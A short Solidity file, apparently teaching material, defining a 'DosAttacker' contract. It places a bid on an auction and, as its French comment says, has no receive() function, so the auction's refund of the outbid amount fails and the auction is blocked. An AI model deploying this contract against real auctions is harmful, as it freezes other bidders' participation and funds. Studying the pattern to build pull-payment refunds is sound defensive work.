// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IAuction {
    function bid() external payable;
}

// Ce contrat n'a pas de receive() : il refuse tout remboursement
contract DosAttacker {
    function attack(address auction) external payable {
        IAuction(auction).bid{value: msg.value}();
    }
}
